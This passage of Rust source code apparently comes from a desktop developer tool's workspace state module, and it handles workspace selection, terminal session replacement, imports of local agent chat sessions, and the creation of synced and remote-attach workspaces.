    /// sole exception: its normal fallback must remain valid.
    fn with_workspace_selection<T>(
        snapshot: &mut AppStateSnapshot,
        select: bool,
        mutate: impl FnOnce(&mut AppStateSnapshot) -> T,
    ) -> T {
        let desktop_selection = snapshot.active_workspace_id.clone();
        let result = mutate(snapshot);
        if !select
            && (desktop_selection.0.is_empty()
                || snapshot
                    .workspaces
                    .iter()
                    .any(|w| w.workspace_id == desktop_selection))
        {
            snapshot.active_workspace_id = desktop_selection;
        }
        result
    }

    /// Record a remote visit without moving the desktop selection or marking
    /// the desktop's current workspace as departed.
    pub fn touch_workspace(&self, workspace_id: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        else {
            return false;
        };
        workspace.last_visited_at = Some(current_time_ms_signed());
        workspace.notification_count = 0;
        let pane_ids = workspace
            .surfaces
            .iter()
            .find(|s| s.surface_id == workspace.active_surface_id)
            .map(|s| collect_pane_ids_from_node(&s.root))
            .unwrap_or_default();
        for id in pane_ids {
            if snapshot.pane_statuses.get(&id) == Some(&PaneStatus::Review) {
                snapshot.pane_statuses.remove(&id);
            }
        }
        for notification in &mut snapshot.notifications {
            if notification.workspace_id.0 == workspace_id {
                notification.read = true;
            }
        }
        true
    }

    pub fn activate_workspace(&self, workspace_id: &str) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        if snapshot
            .workspaces
            .iter()
            .any(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            Self::record_workspace_switch(&mut snapshot, workspace_id);
            return true;
        }
        false
    }

    /// [`Self::activate_workspace`], but returning the revision-stamped
    /// delta to ship instead of a bare "switched" flag. The mutation and the
    /// revision stamp happen under one lock acquisition, so the delta is
    /// ordered exactly where the switch happened in the emit stream. `None`
    /// when `workspace_id` names no workspace (nothing was mutated, no
    /// revision consumed).
    pub fn activate_workspace_delta(&self, workspace_id: &str) -> Option<RevisionedDelta> {
        self.mutate_with_delta(|snapshot| {
            snapshot
                .workspaces
                .iter()
                .any(|workspace| workspace.workspace_id.0 == workspace_id)
                .then(|| Self::record_workspace_switch(snapshot, workspace_id))
        })
    }

    /// The cwd of one workspace, read under the lock without cloning the
    /// whole snapshot. The activate path only needs this one string; a full
    /// `snapshot()` there deep-clones every workspace, surface and pane tree
    /// for it.
    pub fn workspace_cwd(&self, workspace_id: &str) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
            .map(|workspace| workspace.cwd.clone())
    }

    pub fn active_workspace_id(&self) -> String {
        self.inner
            .lock()
            .unwrap()
            .active_workspace_id
            .0
            .clone()
    }

    /// The only linked-issue input the active workspace background refresher
    /// needs. Kept narrow so its five-second cadence never deep-clones pane
    /// trees, terminal history, or unrelated workspaces.
    pub fn workspace_linked_issue_number(&self, workspace_id: &str) -> Option<u64> {
        let snapshot = self.inner.lock().unwrap();
        snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
            .and_then(|workspace| workspace.linked_issue.as_ref().map(|issue| issue.number))
    }

    /// Read every descriptor needed to hydrate one workspace's PTYs under one
    /// state lock. The returned value is intentionally narrow; in particular it
    /// does not clone the workspace's pane tree after extracting session/pane
    /// ids from it.
    pub fn pty_hydration_plan_for_workspace(
        &self,
        workspace_id: &str,
    ) -> Option<PtyHydrationPlan> {
        let snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)?;
        Some(build_pty_hydration_plan(&snapshot, workspace))
    }

    #[cfg(unix)]
    pub(crate) fn workspace_id_for_terminal_session(&self, session_id: &str) -> Option<String> {
        let snapshot = self.inner.lock().unwrap();
        find_workspace_id_for_session(&snapshot.workspaces, session_id).map(|id| id.0)
    }

    /// Narrow one-session form used by normal pane creation. Restored
    /// workspace hydration uses [`Self::pty_hydration_plan_for_workspace`] so
    /// eight panes still cost one state read.
    pub fn pty_hydration_plan_for_session(
        &self,
        session_id: &str,
    ) -> Option<PtyHydrationPlan> {
        let snapshot = self.inner.lock().unwrap();
        let workspace = snapshot.workspaces.iter().find(|workspace| {
            workspace.surfaces.iter().any(|surface| {
                find_terminal_pane_id(&surface.root, session_id).is_some()
            })
        })?;
        let mut plan = build_pty_hydration_plan(&snapshot, workspace);
        plan.sessions
            .retain(|session| session.session_id == session_id);
        (!plan.sessions.is_empty()).then_some(plan)
    }

    /// Rebind a legacy terminal's pane to its journaled successor. The
    /// caller holds the layout write lock and can hand off runtime ownership
    /// under the same state lock before publishing the new identity.
    #[cfg(unix)]
    pub(crate) fn replace_terminal_session(
        &self,
        workspace_id: &str,
        old_session_id: &str,
        replacement_id: &str,
        admit: impl FnOnce() -> bool,
    ) -> Result<bool, String> {
        let mut snapshot = self.inner.lock().unwrap();
        let Some(workspace_index) = snapshot.workspaces.iter()
            .position(|workspace| workspace.workspace_id.0 == workspace_id)
        else {
            return Ok(false);
        };
        let workspace = &snapshot.workspaces[workspace_index];
        let Some(surface_index) = workspace.surfaces.iter()
            .position(|surface| pane_tree_contains_session(&surface.root, old_session_id))
        else {
            return Ok(false);
        };
        if workspace.host_id.is_some() {
            // A workspace move can win before an activated replacement is
            // applied. Preserve the device's binding to the original ID.
            return Ok(false);
        }
        let session_index = snapshot.terminal_sessions.iter()
            .position(|session| session.session_id.0 == old_session_id)
            .ok_or("The restarting terminal has no session record")?;
        if snapshot.terminal_sessions.iter().any(|session| session.session_id.0 == replacement_id)
            || snapshot.workspaces.iter().flat_map(|workspace| &workspace.surfaces)
                .any(|surface| pane_tree_contains_session(&surface.root, replacement_id))
        {
            return Err("The replacement terminal identity is already in use".to_owned());
        }
        if !admit() {
            return Ok(false);
        }
        let replacement = SessionId(replacement_id.to_owned());
        let root = &mut snapshot.workspaces[workspace_index].surfaces[surface_index].root;
        let binding = terminal_session_binding_mut(root, old_session_id)
            .expect("validated terminal binding under the state lock");
        *binding = replacement.clone();

        let session = &mut snapshot.terminal_sessions[session_index];
        session.session_id = replacement.clone();
        session.restore_predecessor_session_id = Some(old_session_id.to_owned());
        session.daemon_unused = false;
        session.state = TerminalSessionState::Starting;
        session.last_message = None;
        session.exit_code = None;
        for notification in &mut snapshot.notifications {
            if notification.workspace_id.0 == workspace_id
                && notification.session_id.as_ref().is_some_and(|id| id.0 == old_session_id)
            {
                notification.session_id = Some(replacement.clone());
            }
        }
        Ok(true)
    }

    pub fn activate_pane(&self, pane_id: &str) -> bool {
        self.activate_pane_with_selection(pane_id, true)
    }

    pub fn activate_pane_with_selection(&self, pane_id: &str, select: bool) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            // Same locate-then-mutate shape as `activate_terminal_session`,
            // for the same borrow reason.
            let mut target: Option<(usize, usize)> = None;
            'search: for (workspace_index, workspace) in snapshot.workspaces.iter().enumerate() {
                for (surface_index, surface) in workspace.surfaces.iter().enumerate() {
                    if pane_tree_contains_pane(&surface.root, pane_id) {
                        target = Some((workspace_index, surface_index));
                        break 'search;
                    }
                }
            }
            let Some((workspace_index, surface_index)) = target else {
                return false;
            };

            let workspace = &mut snapshot.workspaces[workspace_index];
            let workspace_id = workspace.workspace_id.clone();
            workspace.active_surface_id = workspace.surfaces[surface_index].surface_id.clone();
            workspace.surfaces[surface_index].active_pane_id = PaneId(pane_id.to_string());
            // Cross-workspace pane focus is a workspace switch; same-workspace
            // focus is not (see `activate_terminal_session`).
            if select && snapshot.active_workspace_id != workspace_id {
                Self::record_workspace_switch(snapshot, &workspace_id.0);
            }
            true
        })
    }

    /// Stage all pane mutations against a private clone; publish only after the
    /// SQLite transaction commits. Holding this lock serializes workspace claims
    /// with all other app mutations; failed inserts leave both stores unchanged.
    pub(crate) fn import_local_sessions(
        &self,
        db: &crate::database::DatabaseStore,
        sessions: &[crate::local_session_import::ParsedSession],
    ) -> Result<crate::local_session_import::ImportResponse, String> {
        let mut current = self.inner.lock().unwrap();
        let mut candidate = current.clone();
        let selection = candidate.active_workspace_id.clone();
        let response = db.write_local_imports(sessions, |session| {
            let workspace = candidate
                .workspaces
                .iter()
                .find(|w| w.cwd == session.cwd && w.host_id.is_none())
                .map(|w| w.workspace_id.clone())
                .unwrap_or_else(|| {
                    let id = Self::create_empty_workspace_at_path_locked(
                        &mut candidate,
                        PathBuf::from(&session.cwd),
                    );
                    if let Some(w) = candidate
                        .workspaces
                        .iter_mut()
                        .find(|w| w.workspace_id == id)
                    {
                        w.is_git = false;
                        w.attach_only = true;
                        w.imported_snapshot_only = Some(true);
                    }
                    id
                });
            Self::add_import_snapshot_pane(
                &mut candidate,
                &workspace.0,
                &session.provider,
                &session.cwd,
                &session.thread_id(),
                &session.title(),
            )?;
            Ok(workspace.0)
        })?;
        Self::restore_import_selection(&current, &mut candidate);
        candidate.active_workspace_id = selection;
        *current = candidate;
        Ok(response)
    }
    pub(crate) fn persist_local_import_layout(
        &self,
        db: &crate::database::DatabaseStore,
        ids: &[String],
    ) -> Result<(), String> {
        let debouncer = persist_debouncer();
        let _write_guard = debouncer.write_lock.lock().unwrap();
        debouncer.ensure_open()?;
        debouncer.last_snapshot.lock().unwrap().take();
        save_persisted_state(&self.snapshot())?;
        db.complete_local_import_layout(ids)
    }
    pub(crate) fn recover_local_import_layout(
        &self,
        db: &crate::database::DatabaseStore,
    ) -> Result<Vec<String>, String> {
        let mut current = self.inner.lock().unwrap();
        let mut candidate = current.clone();
        let selection = candidate.active_workspace_id.clone();
        let pending = db.pending_local_imports()?;
        let mut ids = Vec::new();
        for (source, thread, provider, workspace, cwd) in pending {
            let Some(record) = db.get_agent_chat_session(&thread) else {
                ids.push(source);
                continue;
            };
            if !candidate
                .workspaces
                .iter()
                .any(|w| w.workspace_id.0 == workspace)
            {
                let id = Self::create_empty_workspace_at_path_locked(
                    &mut candidate,
                    PathBuf::from(&cwd),
                );
                let w = candidate
                    .workspaces
                    .iter_mut()
                    .find(|w| w.workspace_id == id)
                    .unwrap();
                w.workspace_id = WorkspaceId(workspace.clone());
                w.is_git = false;
                w.attach_only = true;
                w.imported_snapshot_only = Some(true);
            }
            Self::add_import_snapshot_pane(
                &mut candidate,
                &workspace,
                &provider,
                &cwd,
                &thread,
                record.title.as_deref().unwrap_or("Imported conversation"),
            )?;
            ids.push(source);
        }
        Self::restore_import_selection(&current, &mut candidate);
        candidate.active_workspace_id = selection;
        *current = candidate;
        Ok(ids)
    }
    fn restore_import_selection(before: &AppStateSnapshot, after: &mut AppStateSnapshot) {
        for old in &before.workspaces {
            if let Some(w) = after
                .workspaces
                .iter_mut()
                .find(|w| w.workspace_id == old.workspace_id)
            {
                w.active_tab_id = old.active_tab_id.clone();
                w.active_surface_id = old.active_surface_id.clone();
                for surface in &old.surfaces {
                    if let Some(s) = w
                        .surfaces
                        .iter_mut()
                        .find(|s| s.surface_id == surface.surface_id)
                    {
                        s.active_pane_id = surface.active_pane_id.clone();
                    }
                }
            }
        }
    }
    fn add_import_snapshot_pane(
        snapshot: &mut AppStateSnapshot,
        workspace: &str,
        provider: &str,
        cwd: &str,
        thread: &str,
        title: &str,
    ) -> Result<(), String> {
        let provider = match provider {
            "claude" => crate::agent_provider::ProviderKind::Claude,
            "codex" => crate::agent_provider::ProviderKind::Codex,
            _ => return Err("unsupported_import_provider".into()),
        };
        let (pane, created) = Self::create_chat_pane_locked(
            snapshot,
            workspace,
            Some(provider),
            Some(cwd.into()),
            Some(crate::presets::LaunchMode::NewTab),
            Some(thread.into()),
        )?;
        if created {
            Self::title_chat_tab_locked(snapshot, workspace, &pane, title);
        }
        Ok(())
    }

    /// Title the tab whose surface is exactly the chat pane `pane`: the
    /// pane, its surface and its tab. A chat split into another tab's
    /// surface keeps that tab's title.
    fn title_chat_tab_locked(
        snapshot: &mut AppStateSnapshot,
        workspace_id: &str,
        pane: &PaneId,
        title: &str,
    ) {
        let Some(w) = snapshot
            .workspaces
            .iter_mut()
            .find(|w| w.workspace_id.0 == workspace_id)
        else {
            return;
        };
        let Some(surface) = w.surfaces.iter_mut().find(|s| {
            matches!(&s.root, PaneNodeSnapshot::AgentChat { pane_id, .. } if pane_id == pane)
        }) else {
            return;
        };
        surface.title = title.into();
        if let PaneNodeSnapshot::AgentChat { title: t, .. } = &mut surface.root {
            *t = title.into();
        }
        if let Some(tab) = w
            .tabs
            .iter_mut()
            .find(|t| t.surface_id.as_ref() == Some(&surface.surface_id))
        {
            tab.title = title.into();
        }
    }

    /// [`Self::title_chat_tab_locked`] for callers outside the lock.
    pub fn title_chat_tab(&self, workspace_id: &str, pane: &PaneId, title: &str) {
        let mut snapshot = self.inner.lock().unwrap();
        Self::title_chat_tab_locked(&mut snapshot, workspace_id, pane, title);
    }
    pub fn create_workspace(&self) -> WorkspaceId {
        self.create_workspace_at_path(current_project_root())
    }

    pub fn create_workspace_at_path(&self, cwd_path: PathBuf) -> WorkspaceId {
        self.create_workspace_with_layout(cwd_path, WorkspacePresetLayout::Single)
    }

    /// Title a freshly-created workspace that has nothing better to go on.
    ///
    /// Prefers the directory's own name (`~/projects/codemux` → `codemux`),
    /// falling back to `Workspace {n}` only when the path has no usable
    /// final component (filesystem root, empty path).
    ///
    /// Why not always `Workspace {n}`: several creation paths never get a
    /// second chance at a name. Worktree creation overwrites the title with
    /// its branch (`set_workspace_worktree`) and the chat surfaces rename
    /// from the first prompt, but "Open project", "Clone", and "New project"
    /// have no branch and no prompt — so their workspaces kept a bare
    /// ordinal forever. The directory name is what the user picked and what
    /// every other tool shows for the same thing.
    ///
    /// Callers that DO have a better name still overwrite this afterwards;
    /// the frontend's `isDefaultWorkspaceTitle` recognises both this shape
    /// and the legacy `Workspace {n}` so auto-naming can still upgrade it.
    fn default_workspace_title(cwd_path: &Path, workspace_index: usize) -> String {
        cwd_path
            .file_name()
            .and_then(|n| n.to_str())
            .map(|n| n.trim())
            .filter(|n| !n.is_empty())
            .map(|n| n.to_string())
            .unwrap_or_else(|| format!("Workspace {workspace_index}"))
    }

    /// Create a workspace with no tabs, surfaces, or terminal sessions.
    /// Used by "Add repository" so the empty workspace state shows.
    pub fn create_empty_workspace_at_path(&self, cwd_path: PathBuf) -> WorkspaceId {
        self.create_empty_workspace_at_path_with_selection(cwd_path, true)
    }

    pub fn create_empty_workspace_at_path_with_selection(
        &self,
        cwd_path: PathBuf,
        select: bool,
    ) -> WorkspaceId {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            Self::create_empty_workspace_at_path_locked(snapshot, cwd_path)
        })
    }

    /// A fresh id for a workspace that is created later, so an admission
    /// record can name the workspace before it exists.
    pub fn reserve_workspace_id() -> WorkspaceId {
        WorkspaceId(next_id("workspace"))
    }

    /// Create the background workspace for a chat an agent started.
    ///
    /// It shares the parent's folder: no worktree, terminals or setup
    /// scripts, and closing it never touches files. Project and host fields
    /// come from the parent so the row nests under it. Idempotent on `id`,
    /// and never changes the active workspace.
    pub fn create_chat_child_workspace(
        &self,
        id: &WorkspaceId,
        parent_workspace_id: &str,
        cwd: &str,
        title: &str,
    ) -> Result<WorkspaceId, String> {
        let mut snapshot = self.inner.lock().unwrap();
        if snapshot.workspaces.iter().any(|w| &w.workspace_id == id) {
            return Ok(id.clone());
        }
        if checkout_being_removed(Path::new(cwd)) {
            return Err(format!("{cwd} is being deleted"));
        }
        let parent = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == parent_workspace_id)
            .cloned()
            .ok_or_else(|| format!("No workspace found for {parent_workspace_id}"))?;
        Self::with_workspace_selection(&mut snapshot, false, |snapshot| {
            Self::insert_chat_child_workspace_locked(
                snapshot,
                id.clone(),
                ChatChildWorkspace {
                    parent_workspace_id: Some(parent.workspace_id.0.clone()),
                    title: title.to_string(),
                    cwd: cwd.to_string(),
                    project_root: parent.project_root.clone(),
                    project_uid: parent.project_uid.clone(),
                    is_git: parent.is_git,
                    git_branch: parent.git_branch.clone(),
                    host_id: parent.host_id,
                    remote_cwd: parent.remote_cwd.clone(),
                    remote_root: parent.remote_root.clone(),
                    attach_only: parent.attach_only,
                    imported_snapshot_only: parent.imported_snapshot_only,
                },
            );
        });
        Ok(id.clone())
    }

    /// Run `check` on the current state and, when it passes, fence `root`
    /// until the returned guard drops: no chat child workspace can be
    /// created or restored inside it meanwhile. Both happen under the state lock, so
    /// none appears between the check and the fence.
    pub fn fence_checkout_removal(
        &self,
        root: &Path,
        check: impl FnOnce(&AppStateSnapshot) -> Result<(), String>,
    ) -> Result<CheckoutRemovalFence, String> {
        let snapshot = self.inner.lock().unwrap();
        check(&snapshot)?;
        REMOVING_CHECKOUTS.lock().unwrap().push(root.to_path_buf());
        Ok(CheckoutRemovalFence(root.to_path_buf()))
    }

    /// Restore an archived chat child workspace with its title, project
    /// fields and parent link. Like creation, it carries no worktree, and
    /// refuses a folder that is gone or being deleted: both are checked
    /// under the state lock, so a deletion either sees this workspace or
    /// has already removed the folder.
    pub fn restore_chat_child_workspace(
        &self,
        entry: &ArchivedWorkspaceSnapshot,
        select: bool,
    ) -> Result<WorkspaceId, String> {
        let mut snapshot = self.inner.lock().unwrap();
        if checkout_being_removed(Path::new(&entry.cwd)) {
            return Err(format!("{} is being deleted", entry.cwd));
        }
        if !Path::new(&entry.cwd).exists() {
            return Err(format!("Nothing left to restore: {} no longer exists on disk.", entry.cwd));
        }
        let id = Self::reserve_workspace_id();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            Self::insert_chat_child_workspace_locked(
                snapshot,
                id.clone(),
                ChatChildWorkspace {
                    parent_workspace_id: entry.parent_workspace_id.clone(),
                    title: entry.title.clone(),
                    cwd: entry.cwd.clone(),
                    project_root: entry.project_root.clone(),
                    project_uid: entry.project_uid.clone(),
                    is_git: entry.is_git,
                    git_branch: entry.git_branch.clone(),
                    // Archiving refuses host-bound and attach-only
                    // workspaces, so an entry never carries either.
                    host_id: None,
                    remote_cwd: None,
                    remote_root: None,
                    attach_only: false,
                    imported_snapshot_only: None,
                },
            );
        });
        Ok(id)
    }

    fn insert_chat_child_workspace_locked(
        snapshot: &mut AppStateSnapshot,
        id: WorkspaceId,
        child: ChatChildWorkspace,
    ) {
        Self::create_empty_workspace_at_path_locked(snapshot, PathBuf::from(&child.cwd));
        let workspace = snapshot
            .workspaces
            .last_mut()
            .expect("workspace was just inserted");
        workspace.workspace_id = id.clone();
        workspace.title = child.title;
        workspace.parent_workspace_id = child.parent_workspace_id;
        workspace.project_root = child.project_root;
        workspace.project_uid = child.project_uid;
        workspace.is_git = child.is_git;
        workspace.git_branch = child.git_branch;
        workspace.host_id = child.host_id;
        workspace.remote_cwd = child.remote_cwd;
        workspace.remote_root = child.remote_root;
        workspace.attach_only = child.attach_only;
        workspace.imported_snapshot_only = child.imported_snapshot_only;
        snapshot.active_workspace_id = id;
    }

    /// Body of [`Self::create_empty_workspace_at_path`], factored out so
    /// callers that already hold the state lock (the atomic
    /// adopt-or-create path) can insert without re-locking.
    fn create_empty_workspace_at_path_locked(
        snapshot: &mut AppStateSnapshot,
        cwd_path: PathBuf,
    ) -> WorkspaceId {
        Self::create_empty_workspace_at_path_locked_with_id(
            snapshot,
            cwd_path,
            Self::reserve_workspace_id(),
        )
    }

    /// [`Self::create_empty_workspace_at_path_locked`] under a caller-chosen
    /// id, so an admission record can name the workspace before it exists.
    fn create_empty_workspace_at_path_locked_with_id(
        snapshot: &mut AppStateSnapshot,
        cwd_path: PathBuf,
        workspace_id: WorkspaceId,
    ) -> WorkspaceId {
        let workspace_index = snapshot.workspaces.len() + 1;
        let cwd = cwd_path.display().to_string();

        snapshot.workspaces.push(WorkspaceSnapshot {
            workspace_id: workspace_id.clone(),
            is_git: true,
            title: Self::default_workspace_title(&cwd_path, workspace_index),
            workspace_type: WorkspaceType::Standard,
            cwd,
            git_branch: None,
            git_ahead: 0,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
            worktree_path: None,
            project_root: None,
            project_uid: None,
            workspace_kind: None,
            protected: false,
            divergent_copy: false,
            pr_number: None,
            pr_state: None,
            pr_url: None,
            pr_head_branch: None,
            prs: Vec::new(),
            base_branch: None,
            provider_kind: None,
            linked_issue: None,
            notifications_muted: false,
            pinned_at: None,
            notification_count: 0,
            latest_agent_state: Some("idle".into()),
            tabs: vec![],
            active_tab_id: String::new(),
            active_surface_id: SurfaceId(String::new()),
            surfaces: vec![],
            host_id: None,
            remote_cwd: None,
            remote_root: None,
            attach_only: false,
            imported_snapshot_only: Some(false),
            last_active_at: Some(current_time_ms_signed()),
            last_visited_at: Some(current_time_ms_signed()),
            parent_workspace_id: None,
        });

        snapshot.active_workspace_id = workspace_id.clone();
        snapshot
            .notifications
            .retain(|notification| notification.workspace_id != workspace_id);
        workspace_id
    }

    /// Create a workspace shell that will receive its files from an
    /// upcoming `workspace_pull_back` call. Differs from
    /// `create_workspace_at_path` and `create_empty_workspace_at_path`
    /// in three ways:
    ///
    /// 1. No git operations run — the rsync from the remote will
    ///    populate the worktree directory; running `git worktree add`
    ///    here would just create files rsync would have to clobber.
    /// 2. `host_id` is set up front, because the caller already knows
    ///    which device the workspace is being pulled from and the
    ///    pull-back path keys off `host_id` to find the remote.
    /// 3. `worktree_path` is set to a path that doesn't exist yet —
    ///    rsync creates it. This is the entire point of the helper.
    ///
    /// Used by `workspaces_adopt_synced` (cross-device adoption) where
    /// we're materialising a workspace another device of the same
    /// account already created and pushed to a host. After this
    /// returns, the caller is expected to immediately call the
    /// existing `workspace_pull_back` machinery to fetch the files.
    pub fn create_synced_workspace_shell(
        &self,
        title: String,
        host_id: i64,
        project_root: Option<String>,
        worktree_path: String,
        git_branch: Option<String>,
    ) -> WorkspaceId {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace_id = WorkspaceId(next_id("workspace"));

        snapshot.workspaces.push(WorkspaceSnapshot {
            workspace_id: workspace_id.clone(),
            is_git: true,
            title,
            workspace_type: WorkspaceType::Standard,
            // `cwd` mirrors `worktree_path` for adopted workspaces —
            // when the user opens the workspace, terminals get
            // spawned in the worktree directory, same as a
            // freshly-created worktree workspace.
            cwd: worktree_path.clone(),
            git_branch,
            git_ahead: 0,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
            worktree_path: Some(worktree_path),
            project_root,
            // Adoption lands at a worktree-style path; project_uid is
            // stamped when the project root is (re)resolved on this
            // device. The synced row already carries the cross-device
            // identity from the poller.
            project_uid: None,
            workspace_kind: Some("worktree".into()),
            protected: false,
            divergent_copy: false,
            pr_number: None,
            pr_state: None,
            pr_url: None,
            pr_head_branch: None,
            prs: Vec::new(),
            base_branch: None,
            provider_kind: None,
            linked_issue: None,
            notifications_muted: false,
            pinned_at: None,
            notification_count: 0,
            latest_agent_state: Some("idle".into()),
            tabs: vec![],
            active_tab_id: String::new(),
            active_surface_id: SurfaceId(String::new()),
            surfaces: vec![],
            // Critical: host_id is set so the pull-back call that
            // follows knows which device to rsync from. It will be
            // cleared to None on successful pull.
            host_id: Some(host_id),
            remote_cwd: None,
            remote_root: None,
            attach_only: false,
            imported_snapshot_only: Some(false),
            // Adoption is not activity. This workspace has a history — it
            // just happened on another device — so stamping `now` would tell
            // the idle sweep a month-old checkout is brand new, and the boot
            // backfill could never correct it because it only fills `None`.
            // Left unknown, the sweep declines to act until the backfill
            // dates the pulled checkout from its own git history.
            last_active_at: None,
            last_visited_at: Some(current_time_ms_signed()),
            parent_workspace_id: None,
        });

        // We deliberately do NOT set this as the active workspace.
        // The user clicked "Pull to this device" from the overview;
        // they should land back in the overview when the pull
        // completes, not in a half-populated pane tree. The frontend
        // can navigate explicitly on success if it wants.
        workspace_id
    }

    /// Like [`create_synced_workspace_shell`], but for adopting a repo's
    /// ROOT (default-branch) checkout — `workspace_kind = "main"`, no
    /// `worktree_path`. The shell lands at `project_root`
    /// (`~/.codemux/projects/<repo>`), NOT in the worktrees tree, so the
    /// adopted root is classified as a genuine repo root rather than a
    /// divergent copy. `host_id` is pre-set so the upcoming pull routes
    /// to the right host; it's cleared on success. `protected` is left
    /// false here and stamped once the pull lands and the root is
    /// verified on its default branch.
    pub fn create_synced_root_shell(
        &self,
        title: String,
        host_id: i64,
        project_root: String,
        git_branch: Option<String>,
    ) -> WorkspaceId {
        let mut snapshot = self.inner.lock().unwrap();
        let workspace_id = WorkspaceId(next_id("workspace"));

        snapshot.workspaces.push(WorkspaceSnapshot {
            workspace_id: workspace_id.clone(),
            is_git: true,
            title,
            workspace_type: WorkspaceType::Standard,
            cwd: project_root.clone(),
            git_branch,
            git_ahead: 0,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
            worktree_path: None,
            project_root: Some(project_root),
            project_uid: None,
            workspace_kind: Some("main".into()),
            protected: false,
            divergent_copy: false,
            pr_number: None,
            pr_state: None,
            pr_url: None,
            pr_head_branch: None,
            prs: Vec::new(),
            base_branch: None,
            provider_kind: None,
            linked_issue: None,
            notifications_muted: false,
            pinned_at: None,
            notification_count: 0,
            latest_agent_state: Some("idle".into()),
            tabs: vec![],
            active_tab_id: String::new(),
            active_surface_id: SurfaceId(String::new()),
            surfaces: vec![],
            host_id: Some(host_id),
            remote_cwd: None,
            remote_root: None,
            attach_only: false,
            imported_snapshot_only: Some(false),
            // Same as [`create_synced_workspace_shell`]: an adopted root
            // carries history from the device that made it, so it is left
            // unknown for the backfill to date rather than faked as `now`.
            last_active_at: None,
            last_visited_at: Some(current_time_ms_signed()),
            parent_workspace_id: None,
        });

        workspace_id
    }

    /// Create an **attach-in-place** workspace: a local workspace that is
    /// operated directly on its host (`host_id`), with its files staying
    /// on the host (`remote_cwd`) and **nothing copied to this device**.
    /// This backs the "Open on host" overview action.
    ///
    /// Unlike [`create_synced_workspace_shell`] / [`create_synced_root_shell`]
    /// (which are empty placeholders awaiting an rsync pull), this builds a
    /// ready-to-use single-terminal layout: opening the workspace
    /// immediately spawns a shell on the host (the daemon-backed terminal
    /// path routes `host_id`-bearing workspaces through the SSH-tunneled
    /// remote daemon, and prefers `remote_cwd` as the spawn directory).
    ///
    /// `attach_only` is set so every file-system-bound code path (git info,
    /// worktree deletion, re-push) is skipped and the only teardown is a
    /// detach that leaves the host process running.
    #[allow(clippy::too_many_arguments)]
    pub fn create_remote_attach_workspace(
        &self,
        title: String,
        host_id: i64,
        remote_cwd: String,
        git_branch: Option<String>,
        project_root: Option<String>,
        project_uid: Option<String>,
        workspace_kind: Option<String>,
    ) -> WorkspaceId {
        let mut snapshot = self.inner.lock().unwrap();
        Self::create_remote_attach_workspace_locked(
            &mut snapshot,
            RemoteAttachWorkspace {
                title,
                host_id,
                remote_cwd,
                is_git: true,
                git_branch,
                // A host workspace's project root, as the host reported it,
                // so it is also the root on the host.
                remote_root: project_root.clone(),
                project_root,
                project_uid,
                workspace_kind,
            },
            None,
        )
    }

    /// Create the attach-in-place workspace a thread started on a device
    /// runs in. With `initial_chat` its first pane is that thread's agent
    /// chat, published atomically like [`Self::materialize_chat_workspace`];
    /// without one it gets the single terminal of
    /// [`Self::create_remote_attach_workspace`]. `select = false` keeps the
    /// current selection.
    pub fn create_remote_workspace_with_selection(
        &self,
        spec: RemoteAttachWorkspace,
        initial_chat: Option<InitialChatPane>,
        select: bool,
    ) -> WorkspaceId {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            Self::create_remote_attach_workspace_locked(snapshot, spec, initial_chat)
        })
    }

    fn create_remote_attach_workspace_locked(
        snapshot: &mut AppStateSnapshot,
        spec: RemoteAttachWorkspace,
        initial_chat: Option<InitialChatPane>,
    ) -> WorkspaceId {
        let RemoteAttachWorkspace {
            title,
            host_id,
            remote_cwd,
            is_git,
            git_branch,
            project_root,
            remote_root,
            project_uid,
            workspace_kind,
        } = spec;
        let workspace_id = WorkspaceId(next_id("workspace"));

        // A chat workspace starts empty; the chat pane below becomes its
        // first tab.
        let (tabs, active_tab_id, active_surface_id, surfaces) = if initial_chat.is_some() {
            (
                Vec::new(),
                String::new(),
                SurfaceId(String::new()),
                Vec::new(),
            )
        } else {
            let surface_id = SurfaceId(next_id("surface"));
            let session_id = SessionId(next_id("session"));
            let base_terminal_index = snapshot.terminal_sessions.len() + 1;

            // A single shell session whose cwd is the host directory. The
            // daemon-backed spawn path re-derives the effective cwd from
            // `remote_cwd`, so this value is informational, but we keep it
            // consistent so the UI shows the right path.
            snapshot.terminal_sessions.push(TerminalSessionSnapshot {
                session_id: session_id.clone(),
                daemon_unused: true,
                restore_predecessor_session_id: None,
                title: format!("Terminal {base_terminal_index}"),
                shell: None,
                cwd: remote_cwd.clone(),
                cols: 80,
                rows: 24,
                state: TerminalSessionState::Starting,
                last_message: Some("Preparing shell session".into()),
                exit_code: None,
                original_command: None,
                adapter_captures: Default::default(),
            });

            let pane_id = PaneId(next_id("pane"));
            let root = PaneNodeSnapshot::Terminal {
                pane_id: pane_id.clone(),
                session_id,
                title: "Terminal".into(),
            };
            let default_tab_id = next_id("tab");
            (
                vec![TabSnapshot {
                    tab_id: default_tab_id.clone(),
                    kind: TabKind::Terminal,
                    title: "Terminal".into(),
                    surface_id: Some(surface_id.clone()),
                    browser_id: None,
                    icon: None,
                }],
                default_tab_id,
                surface_id.clone(),
                vec![SurfaceSnapshot {
                    surface_id,
                    title: "Main Surface".into(),
                    active_pane_id: pane_id,
                    root,
                }],
            )
        };

        snapshot.workspaces.push(WorkspaceSnapshot {
            workspace_id: workspace_id.clone(),
            is_git,
            title,
            workspace_type: WorkspaceType::Standard,
